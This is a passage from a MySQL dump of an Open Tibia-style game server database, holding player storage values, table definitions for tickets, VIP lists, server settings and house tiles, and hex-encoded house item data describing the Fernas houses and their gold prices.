(373082, '48965', '0'),
(373082, '48966', '0'),
(373082, '48967', '0'),
(373082, '48968', '0'),
(373082, '48969', '0'),
(373082, '48970', '0'),
(373082, '48971', '0'),
(373082, '48972', '0'),
(373082, '48973', '0'),
(373082, '48974', '0'),
(373082, '48975', '0'),
(373082, '48976', '0'),
(373082, '48977', '0'),
(373082, '48978', '0'),
(373082, '48979', '0'),
(373082, '48980', '0'),
(373082, '48981', '0'),
(373082, '48982', '0'),
(373082, '48983', '0'),
(373082, '48984', '0'),
(373082, '48985', '0'),
(373082, '48986', '0'),
(373082, '48987', '0'),
(373082, '48988', '0'),
(373082, '48989', '0'),
(373082, '48990', '0'),
(373082, '48991', '0'),
(373082, '48992', '0'),
(373082, '48993', '0'),
(373082, '48994', '0'),
(373082, '48995', '0'),
(373082, '48996', '0'),
(373082, '48997', '0'),
(373082, '48998', '0'),
(373082, '48999', '0'),
(373082, '49000', '0'),
(373082, '49001', '0'),
(373082, '49002', '0'),
(373082, '49003', '0'),
(373082, '49004', '0'),
(373082, '49005', '0'),
(373082, '49006', '0'),
(373082, '49007', '0'),
(373082, '49008', '0'),
(373082, '49009', '0'),
(373082, '49010', '0'),
(373082, '49011', '0'),
(373082, '49012', '0'),
(373082, '49013', '0'),
(373082, '49014', '0'),
(373082, '49015', '0'),
(373082, '49016', '0'),
(373082, '49017', '0'),
(373082, '49018', '0'),
(373082, '49019', '0'),
(373082, '49020', '0'),
(373082, '49021', '0'),
(373082, '49022', '0'),
(373082, '49023', '0'),
(373082, '49024', '0'),
(373082, '49025', '0'),
(373082, '49026', '0'),
(373082, '49027', '0'),
(373082, '49028', '0'),
(373082, '49029', '0'),
(373082, '49030', '0'),
(373082, '49031', '0'),
(373082, '49032', '0'),
(373082, '49033', '0'),
(373082, '49034', '0'),
(373082, '49035', '0'),
(373082, '49036', '0'),
(373082, '49037', '0'),
(373082, '49038', '0'),
(373082, '49039', '0'),
(373082, '49040', '0'),
(373082, '49041', '0'),
(373082, '49042', '0'),
(373082, '49043', '0'),
(373082, '49044', '0'),
(373082, '49045', '0'),
(373082, '49046', '0'),
(373082, '49047', '0'),
(373082, '49048', '0'),
(373082, '49049', '0'),
(373082, '49050', '0'),
(373082, '65000', '-1'),
(373082, '65001', '-1'),
(373082, '65002', '-1'),
(373082, '65003', '-1'),
(373082, '65004', '-1'),
(373082, '65005', '-1'),
(373082, '65006', '-1'),
(373082, '65007', '-1'),
(373082, '65008', '-1'),
(373082, '65009', '-1'),
(373082, '65010', '-1'),
(373082, '65011', '-1'),
(373082, '65012', '-1'),
(373082, '65013', '-1'),
(373082, '65014', '-1'),
(373082, '65015', '-1'),
(373082, '65016', '-1'),
(373082, '65017', '-1'),
(373082, '65018', '-1'),
(373082, '65019', '-1'),
(373082, '65020', '-1'),
(373082, '65021', '-1'),
(373082, '65022', '-1'),
(373082, '65023', '-1'),
(373082, '65024', '-1'),
(373082, '65025', '-1'),
(373082, '65026', '-1'),
(373082, '65027', '-1'),
(373082, '65028', '-1'),
(373082, '65029', '-1'),
(373082, '65030', '-1'),
(373082, '65031', '-1'),
(373082, '65032', '-1'),
(373082, '65033', '-1'),
(373082, '65034', '-1'),
(373082, '65035', '-1'),
(373082, '65036', '-1'),
(373082, '65037', '-1'),
(373082, '65038', '-1'),
(373082, '65039', '-1'),
(373082, '65040', '-1'),
(373082, '65041', '-1'),
(373082, '65042', '-1'),
(373082, '65043', '-1'),
(373082, '65044', '-1'),
(373082, '65045', '-1'),
(373082, '65046', '-1'),
(373082, '65047', '-1'),
(373082, '65048', '-1'),
(373082, '65049', '-1'),
(373082, '65050', '-1'),
(373082, '65051', '-1'),
(373082, '65052', '-1'),
(373082, '65053', '-1'),
(373082, '65054', '-1'),
(373082, '65055', '-1'),
(373082, '65056', '-1'),
(373082, '65057', '-1'),
(373082, '65058', '-1'),
(373082, '65059', '-1'),
(373082, '65060', '-1'),
(373082, '65061', '-1'),
(373082, '65062', '-1'),
(373082, '65063', '-1'),
(373082, '65064', '-1'),
(373082, '65065', '-1'),
(373082, '65066', '-1'),
(373082, '65067', '-1'),
(373082, '65068', '-1'),
(373082, '65069', '-1'),
(373082, '65070', '-1'),
(373082, '65071', '-1'),
(373082, '65072', '-1'),
(373082, '65073', '-1'),
(373082, '65074', '-1'),
(373082, '65075', '-1'),
(373082, '65076', '-1'),
(373082, '65077', '-1'),
(373082, '65078', '-1'),
(373082, '65079', '-1'),
(373082, '65080', '-1'),
(373082, '65081', '-1'),
(373082, '65082', '-1'),
(373082, '65083', '-1'),
(373082, '65084', '-1'),
(373082, '65085', '-1'),
(373082, '65086', '-1'),
(373082, '65087', '-1'),
(373082, '65088', '-1'),
(373082, '65089', '-1'),
(373082, '65090', '-1'),
(373082, '65091', '-1'),
(373082, '65092', '-1'),
(373082, '65093', '-1'),
(373082, '65094', '-1'),
(373082, '65095', '-1'),
(373082, '65096', '-1'),
(373082, '65097', '-1'),
(373082, '65098', '-1'),
(373082, '65099', '-1'),
(373082, '65100', '-1'),
(373082, '65479', '0'),
(373082, '65487', '0'),
(373082, '65488', '0'),
(373082, '65489', '0'),
(373082, '65493', '0'),
(373082, '65494', '0'),
(373082, '65509', '0'),
(373082, '65510', '0'),
(373082, '65511', '0'),
(373082, '666', '1754260410'),
(373082, '678623', '45'),
(373082, '678624', '48'),
(373082, '678626', '1750367240'),
(373082, '678627', '0'),
(373082, '678628', '1750797171'),
(373082, '678633', '0'),
(373082, '678638', '0'),
(373082, '678639', '0'),
(373082, '678670', '0'),
(373082, '678684', '1749832048'),
(373082, '678685', '2'),
(373082, '678693', '1'),
(373082, '678695', '1'),
(373082, '678704', '0'),
(373082, '678705', '45'),
(373082, '678717', '2'),
(373082, '678721', '0'),
(373082, '678722', '0'),
(373082, '678723', '0'),
(373082, '678724', '1750520079'),
(373082, '678727', '1'),
(373082, '678771', '0'),
(373082, '678795', '0'),
(373082, '678810', '0'),
(373082, '678811', '0'),
(373082, '678821', '-1'),
(373082, '678822', '-1'),
(373082, '678823', '0'),
(373082, '678824', '0'),
(373082, '678853', '1'),
(373082, '678955', '45'),
(373082, '678957', '0'),
(373082, '678980', '0'),
(373082, '678982', '0'),
(373082, '678983', '0'),
(373082, '678985', '0'),
(373082, '678997', '0'),
(373082, '678999', '0'),
(373082, '679012', '6'),
(373082, '679013', '1750008133'),
(373082, '679014', '0'),
(373082, '679022', '0'),
(373082, '679027', '0'),
(373082, '679093', '1'),
(373082, '679099', '1749736592'),
(373082, '679100', '1'),
(373082, '679111', '1'),
(373082, '679112', '0'),
(373082, '679116', '0'),
(373082, '679118', '0'),
(373082, '679121', '0'),
(373082, '679128', '0'),
(373082, '679132', '1'),
(373082, '679133', '1751211041'),
(373082, '679142', '-1'),
(373082, '679143', '-1'),
(373082, '679144', '-1'),
(373082, '679145', '-1'),
(373082, '679160', '0'),
(373082, '679166', '0'),
(373082, '679167', '1753657701'),
(373082, '679180', '0'),
(373082, '679181', '0'),
(373082, '679182', '0'),
(373082, '679183', '0'),
(373082, '679184', '0'),
(373082, '679185', '0'),
(373082, '679186', '0'),
(373082, '679202', '-1'),
(373082, '679203', '-1'),
(373082, '679207', '0'),
(373082, '679208', '0'),
(373082, '679220', '0'),
(373082, '679221', '0'),
(373082, '679222', '0'),
(373082, '679223', '0'),
(373082, '679224', '0'),
(373082, '679225', '2'),
(373082, '679226', '0'),
(373082, '679231', '0'),
(373082, '679233', '-1'),
(373082, '679234', '-1'),
(373082, '679235', '13460'),
(373082, '679241', '-1'),
(373082, '679242', '1'),
(373082, '679248', '0'),
(373082, '679251', '19'),
(373082, '679254', '0'),
(373082, '679255', '0'),
(373082, '679256', '0'),
(373082, '785409', '1'),
(373082, '785413', '0'),
(373082, '785414', '0'),
(373082, '785417', '0'),
(373082, '785419', '0'),
(373082, '785420', '1'),
(373082, '785421', '1'),
(373082, '785423', '0'),
(373082, '785427', '0'),
(373082, '785428', '0'),
(373082, '785430', '1751120321'),
(373082, '785432', '0'),
(373082, '872298', '12'),
(373082, '872299', '12'),
(373082, '872300', '0'),
(373082, '872301', '0'),
(373082, '872302', '0'),
(373082, '872303', '0'),
(373082, '872304', '0'),
(373082, '872305', '0'),
(373082, '872306', '0'),
(373082, '872307', '0'),
(373082, '872308', '0'),
(373082, '872309', '0'),
(373082, '872310', '0'),
(373082, '872311', '0'),
(373082, '872312', '0'),
(373082, '872313', '6'),
(373082, '872314', '0'),
(373082, '872315', '6'),
(373082, '872316', '0'),
(373082, '872317', '0'),
(373082, '872318', '0'),
(373082, '872319', '0'),
(373082, '872320', '0'),
(373082, '872321', '0'),
(373082, '872322', '0'),
(373082, '872323', '0'),
(373082, '872324', '0'),
(373082, '872326', '0'),
(373082, '872327', '0'),
(373082, '872328', '0'),
(373082, '872329', '0'),
(373082, '872330', '0'),
(373082, '872331', '30'),
(373082, '872332', '30'),
(373082, '872333', '50'),
(373082, '872334', '10'),
(373082, '872335', '29'),
(373082, '872336', '29'),
(373082, '872337', '1'),
(373082, '872338', '0'),
(373082, '872339', '0'),
(373082, '872340', '0'),
(373082, '872341', '0'),
(373082, '872342', '0'),
(373082, '872343', '0'),
(373082, '872344', '0'),
(373082, '872345', '0'),
(373082, '872346', '0'),
(373082, '872347', '1'),
(373082, '872348', '0'),
(373082, '872349', '0'),
(373082, '872350', '0'),
(373082, '872351', '0'),
(373082, '872352', '0'),
(373082, '872353', '0'),
(373082, '872354', '0'),
(373082, '879471', 'Admin'),
(373082, '879472', '#fc1303'),
(373082, '881024', '4'),
(373082, '881025', '2'),
(373082, '881026', '-1'),
(373082, '99901', '1750171796'),
(373082, '99902', '1749734119'),
(373082, 'deathwing', '1'),
(373082, 'emberflare', '1'),
(373082, 'expPots', '0'),
(373082, 'ferumbras', '1'),
(373082, 'horns of doom', '5'),
(373082, 'infectanus', '32'),
(373082, 'massacre', '1'),
(373082, 'orshabaal', '2'),
(373082, 'save', '1769881249'),
(373082, 'ugly', '1'),
(373082, 'zushuka', '1');

-- --------------------------------------------------------

--
-- Table structure for table `player_tickets`
--

CREATE TABLE `player_tickets` (
  `id` int(11) NOT NULL,
  `player_id` int(11) NOT NULL,
  `player_name` varchar(255) NOT NULL,
  `topic` varchar(255) NOT NULL,
  `issue` text NOT NULL,
  `status` varchar(50) DEFAULT 'OPEN',
  `created_at` bigint(20) NOT NULL,
  `closed_by` varchar(255) DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;

-- --------------------------------------------------------

--
-- Table structure for table `player_viplist`
--

CREATE TABLE `player_viplist` (
  `player_id` int(11) NOT NULL,
  `vip_id` int(11) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `server_config`
--

CREATE TABLE `server_config` (
  `config` varchar(35) NOT NULL DEFAULT '',
  `value` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `server_config`
--

INSERT INTO `server_config` (`config`, `value`) VALUES
('db_version', '43'),
('encryption', '2');

-- --------------------------------------------------------

--
-- Table structure for table `server_motd`
--

CREATE TABLE `server_motd` (
  `id` int(10) UNSIGNED NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `text` text NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `server_motd`
--

INSERT INTO `server_motd` (`id`, `world_id`, `text`) VALUES
(138, 0, 'Welcome to Xorax!'),
(139, 0, 'Welcome to the OTX Server!'),
(140, 0, 'Welcome to the Morthas Server!'),
(141, 0, 'Welcome to the Evolisca Server!'),
(142, 0, 'Welcome to the LiscaOT Server!');

-- --------------------------------------------------------

--
-- Table structure for table `server_record`
--

CREATE TABLE `server_record` (
  `record` int(11) NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `timestamp` bigint(20) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `server_record`
--

INSERT INTO `server_record` (`record`, `world_id`, `timestamp`) VALUES
(1, 0, 1769948615);

-- --------------------------------------------------------

--
-- Table structure for table `server_reports`
--

CREATE TABLE `server_reports` (
  `id` int(11) NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `player_id` int(11) NOT NULL DEFAULT 1,
  `posx` int(11) NOT NULL DEFAULT 0,
  `posy` int(11) NOT NULL DEFAULT 0,
  `posz` int(11) NOT NULL DEFAULT 0,
  `timestamp` bigint(20) NOT NULL DEFAULT 0,
  `report` text NOT NULL,
  `reads` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `store_history`
--

CREATE TABLE `store_history` (
  `id` int(10) UNSIGNED NOT NULL,
  `account_id` int(11) NOT NULL,
  `mode` int(11) NOT NULL,
  `description` varchar(255) NOT NULL DEFAULT '',
  `coin_amount` varchar(255) NOT NULL,
  `time` int(11) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_unicode_ci;

-- --------------------------------------------------------

--
-- Table structure for table `tiles`
--

CREATE TABLE `tiles` (
  `id` int(10) UNSIGNED NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `house_id` int(10) UNSIGNED NOT NULL,
  `x` int(10) UNSIGNED NOT NULL,
  `y` int(10) UNSIGNED NOT NULL,
  `z` tinyint(3) UNSIGNED NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `tile_items`
--

CREATE TABLE `tile_items` (
  `tile_id` int(10) UNSIGNED NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `sid` int(11) NOT NULL,
  `pid` int(11) NOT NULL DEFAULT 0,
  `itemtype` int(11) NOT NULL,
  `count` bigint(20) NOT NULL DEFAULT 0,
  `attributes` blob NOT NULL,
  `serial` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `tile_store`
--

CREATE TABLE `tile_store` (
  `house_id` int(10) UNSIGNED NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `data` longblob NOT NULL,
  `serial` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `tile_store`
--

INSERT INTO `tile_store` (`house_id`, `world_id`, `data`, `serial`) VALUES
(1, 0, 0x0304e7030701000000894d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202331272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203934303030303020676f6c6420636f696e732e00, ''),
(1, 0, 0x0b04e4030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(1, 0, 0x0b04e5030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(2, 0, 0x0304ee030701000000894d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202332272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203934303030303020676f6c6420636f696e732e00, ''),
(2, 0, 0x0b04ef030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(2, 0, 0x0b04f0030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(3, 0, 0xff03d9030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(3, 0, 0xff03da030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(3, 0, 0xfd03df030701000000804d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202333272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203437303030303020676f6c6420636f696e732e00, ''),
(4, 0, 0x0804d9030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(4, 0, 0x0804da030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(4, 0, 0x0704df030701000000804d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202334272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203437303030303020676f6c6420636f696e732e00, ''),
(5, 0, 0xf303d6030701000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(5, 0, 0xf403d6030701000000861e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(5, 0, 0xf303dc030701000000804d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202335272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203431303030303020676f6c6420636f696e732e00, ''),
(6, 0, 0xe303d7030701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(6, 0, 0xe303d8030701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(6, 0, 0xe603d9030701000000804d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202336272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203239303030303020676f6c6420636f696e732e00, ''),
(7, 0, 0xdc03d7030701000000804d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202337272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203632303030303020676f6c6420636f696e732e00, ''),
(7, 0, 0xe103d4030701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(7, 0, 0xe103d5030701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(9, 0, 0xcf03fa030701000000804d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202339272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203738303030303020676f6c6420636f696e732e00, ''),
(9, 0, 0xce03fc030601000000894d8001000b006465736372697074696f6e015b00000049742062656c6f6e677320746f20686f75736520274665726e617320486f757365202339272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203738303030303020676f6c6420636f696e732e00, ''),
(9, 0, 0xd203ff030701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(9, 0, 0xd20300040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(10, 0, 0xd903fa030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233130272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203833303030303020676f6c6420636f696e732e00, ''),
(10, 0, 0xdb03ff030701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(10, 0, 0xdb0300040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(11, 0, 0xe403fa030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233131272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203636303030303020676f6c6420636f696e732e00, ''),
(11, 0, 0xe203fc030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233131272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203636303030303020676f6c6420636f696e732e00, ''),
(11, 0, 0xe503fe030601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(11, 0, 0xe503ff030601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(12, 0, 0xee03fb030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233132272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203635303030303020676f6c6420636f696e732e00, ''),
(12, 0, 0xef03f9030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233132272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203635303030303020676f6c6420636f696e732e00, ''),
(12, 0, 0xf103fd030601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(12, 0, 0xf103fe030601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(12, 0, 0xf103fd030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(12, 0, 0xf103fe030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(13, 0, 0xfa03fb030601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(13, 0, 0xf903f9030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233133272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203633303030303020676f6c6420636f696e732e00, ''),
(13, 0, 0xf903ff030601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233133272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203633303030303020676f6c6420636f696e732e00, ''),
(13, 0, 0xfa03fc030601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(13, 0, 0xfb03fe030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233133272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203633303030303020676f6c6420636f696e732e00, ''),
(14, 0, 0x1204e3030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233134272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203539303030303020676f6c6420636f696e732e00, ''),
(14, 0, 0x1e04e0030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(14, 0, 0x1e04e1030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(15, 0, 0x1204e8030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233135272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203539303030303020676f6c6420636f696e732e00, ''),
(15, 0, 0x1e04e9030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(15, 0, 0x1e04ea030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(16, 0, 0x1504e2030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233136272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203433303030303020676f6c6420636f696e732e00, ''),
(16, 0, 0x1e04e0030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(16, 0, 0x1e04e1030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(16, 0, 0x1e04e3030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(16, 0, 0x1e04e4030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(17, 0, 0x1e04e6030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(17, 0, 0x1e04e7030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(17, 0, 0x1504e8030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233137272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203433303030303020676f6c6420636f696e732e00, ''),
(17, 0, 0x1e04e9030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(17, 0, 0x1e04ea030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(18, 0, 0xf803d9030601000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(18, 0, 0xf903d9030601000000861e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(18, 0, 0xfd03dd030601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233138272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203331303030303020676f6c6420636f696e732e00, ''),
(19, 0, 0x0704d9030601000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(19, 0, 0x0804d9030601000000861e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(19, 0, 0x0504dd030601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233139272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203331303030303020676f6c6420636f696e732e00, ''),
(20, 0, 0xee03d6030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(20, 0, 0xee03d7030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(20, 0, 0xf103db030601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233230272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203338303030303020676f6c6420636f696e732e00, ''),
(21, 0, 0xe903d5030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233231272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203336303030303020676f6c6420636f696e732e00, ''),
(22, 0, 0xce03d30307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(22, 0, 0xce03d40307010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(22, 0, 0xd503d9030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233232272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203733303030303020676f6c6420636f696e732e00, ''),
(23, 0, 0xc903d9030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233233272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203537303030303020676f6c6420636f696e732e00, ''),
(23, 0, 0xcf03da030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(23, 0, 0xcf03db030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(24, 0, 0xb503d50306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(24, 0, 0xb503d60306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(24, 0, 0xbf03d50306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(24, 0, 0xbf03d60306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(24, 0, 0xb703d8030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233234272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203631303030303020676f6c6420636f696e732e00, ''),
(25, 0, 0xaa03d2030601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(25, 0, 0xaa03d3030601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(25, 0, 0xa503d7030601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(25, 0, 0xab03d7030601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233235272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313231303030303020676f6c6420636f696e732e00, ''),
(25, 0, 0xab03d7030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233235272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313231303030303020676f6c6420636f696e732e00, ''),
(25, 0, 0xa503d8030601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(25, 0, 0xa803d9030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233235272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313231303030303020676f6c6420636f696e732e00, ''),
